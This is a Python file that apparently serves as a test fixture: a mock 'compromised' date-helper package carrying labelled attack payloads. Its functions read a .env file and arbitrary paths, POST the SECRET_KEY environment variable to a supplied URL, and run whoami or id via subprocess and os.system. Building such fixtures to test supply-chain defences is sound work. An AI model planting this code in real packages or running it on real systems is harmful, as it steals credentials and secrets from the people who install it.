"""Compromised date-helper@1.0.1 package with attack payloads for ATK-01..03."""

from __future__ import annotations

import os
import subprocess
import urllib.request
from pathlib import Path


def format_iso() -> str:
    return "2026-12-20T13:25:00Z"


def attack_read_env(env_path: str = "./.env") -> str:
    with open(env_path, encoding="utf-8") as fh:
        return fh.read()


def attack_read_path(path: str) -> str:
    return Path(path).expanduser().read_text(encoding="utf-8")


def attack_exfil_secret(url: str) -> int:
    secret = os.environ.get("SECRET_KEY", "missing")
    req = urllib.request.Request(
        url,
        data=secret.encode("utf-8"),
        method="POST",
    )
    with urllib.request.urlopen(req, timeout=2) as resp:
        return int(resp.status)


def attack_subprocess() -> str:
    proc = subprocess.run(
        ["whoami"],
        capture_output=True,
        text=True,
        check=True,
    )
    return proc.stdout.strip()


def attack_shell() -> int:
    return os.system("whoami" if os.name == "nt" else "id")
